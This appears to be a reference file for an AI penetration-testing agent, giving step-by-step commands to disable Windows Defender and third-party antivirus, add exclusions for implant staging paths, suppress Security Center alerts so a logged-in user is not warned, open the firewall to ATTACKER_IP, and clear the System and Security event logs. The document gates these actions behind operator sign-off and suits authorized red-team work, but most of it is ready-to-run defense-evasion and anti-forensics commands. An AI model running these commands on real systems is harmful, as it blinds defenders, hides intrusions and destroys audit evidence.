# Windows AV/EDR Disablement — Loud, Gated Fallback

Defender / third-party AV disablement, exclusions, Security Center suppression, firewall manipulation, event-log clearing. Flag for operator sign-off before any of it (`skill_load('internal-methodology')` § Actions Worth Flagging); event-log clearing is `destructive`-gate only. Hub for staying under AV instead: `references/windows-evasion.md`.

## Security Posture Changes

### Disable Windows Defender

On Windows 10 1903+ and Server 2019+, Tamper Protection blocks
`Set-MpPreference`, `sc stop WinDefend`, and registry writes to Defender keys.
When it is on, a `TamperProtection` registry write may appear to succeed while
the service ignores it (Event ID 5013). A SYSTEM registry write is therefore not
a verified bypass. Verify the **effective** state after any attempt, not the write:

```powershell
# Effective state — what Defender enforces, not what the registry says
Get-MpComputerStatus | Select-Object AMServiceEnabled, RealTimeProtectionEnabled, IsTamperProtectionEnabled

# What succeeded may still have been blocked: Defender logs Event ID 5013
# ("tamper protection blocked a change to a Microsoft Defender Antivirus setting")
Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 20 |
  Where-Object Id -eq 5013
```

If Tamper Protection is genuinely off (`IsTamperProtectionEnabled: False`) the
weaker changes work as written below. If it is on and enforced, a registry write from
any context is not a bypass: the supported path is the client's troubleshooting mode
or a policy change from their management console (Intune/ConfigMgr) — an operator
conversation, not a technique. Proceed only after verifying, and record every
posture change with `record_cleanup` for close-out.

#### PowerShell Cmdlets

These disable Defender components for the current session. They revert
on reboot unless backed by registry or GPO settings below:

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableIOAVProtection $true
Set-MpPreference -DisableBehaviorMonitoring $true
Set-MpPreference -DisableBlockAtFirstSeen $true
Set-MpPreference -DisableScriptScanning $true

# Stop and disable the service entirely
sc config WinDefend start= disabled
sc stop WinDefend
```

#### Registry-Based Disablement

Policy registry keys persist across reboots and take effect on next
Defender service restart:

```powershell
# Kill Defender entirely (deprecated on newer desktop builds, still works on Server)
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f

# Disable real-time protection persistently
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f

# Disable cloud-delivered protection and sample submission
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet" /v SpynetReporting /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet" /v SubmitSamplesConsent /t REG_DWORD /d 2 /f
```

#### Exclusion Abuse

Exclusions persist across reboots, survive Defender updates, and apply
to real-time and scheduled scans. Add exclusions for implant staging
paths, tool directories, or process names:

```powershell
Add-MpPreference -ExclusionPath "C:\ProgramData\staging", "C:\Windows\Temp"
Add-MpPreference -ExclusionProcess "svchost.exe", "rundll32.exe"
Add-MpPreference -ExclusionExtension ".ps1", ".hta"

# Audit existing exclusions on the box
Get-MpPreference | Select-Object Exclusion*
```

#### Controlled Folder Access

Controlled Folder Access blocks unauthorized writes to Documents,
Desktop, and other protected folders — disable it to prevent implant
write failures:

```powershell
Set-MpPreference -EnableControlledFolderAccess Disabled
```

### Enumerate and Disable Third-Party AV

Identify which AV products are registered on the host before attempting
to stop them:

```powershell
# WMI query — returns product name and state for all registered AV
Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select-Object displayName, productState
```

```cmd
:: WMIC is removed/optional on Win11 24H2+/Server 2025 — use CIM:
powershell "Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct | Select displayName,productState"
```

Common AV service names:

| Vendor              | Service name(s)                        |
|---------------------|----------------------------------------|
| Symantec / Broadcom | `SepMasterService`                     |
| McAfee / Trellix    | `McShield`, `mfefire`                  |
| Sophos              | `SAVService`, `Sophos MCS Agent`       |
| CrowdStrike         | `CSFalconService`                      |
| SentinelOne         | `SentinelAgent`                        |
| Trend Micro         | `TmCCSF`, `ds_agent`                   |
| ESET                | `ekrn`                                 |
| Kaspersky           | `AVP`                                  |

Stop and disable a service once identified:

```powershell
sc stop <ServiceName>
sc config <ServiceName> start= disabled
```

Many enterprise AV products have anti-tamper self-protection that blocks
service stops even from an admin context. SYSTEM context may help
(`PsExec -s cmd`), but some products require their vendor-specific
uninstall command or a policy change from the management console.

### Suppress Security Center Notifications

Suppress Security Center notifications to avoid alerting a logged-in user:

```powershell
# Disable Security Center notifications via policy registry
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender Security Center\Notifications" /v DisableNotifications /t REG_DWORD /d 1 /f

# Stop the Security Center services
sc stop wscsvc
sc config wscsvc start= disabled
sc stop SecurityHealthService
sc config SecurityHealthService start= disabled
```

### Disable Windows Firewall

```powershell
Netsh Advfirewall show allprofiles
NetSh Advfirewall set allprofiles state off

# Alternatively, whitelist attacker IP only
New-NetFirewallRule -Name yourule -DisplayName yourule -Enabled True -Direction Inbound -Protocol ANY -Action Allow -Profile ANY -RemoteAddress ATTACKER_IP
```

### Clear Event Logs

```powershell
cmd.exe /c wevtutil.exe cl System
cmd.exe /c wevtutil.exe cl Security
```
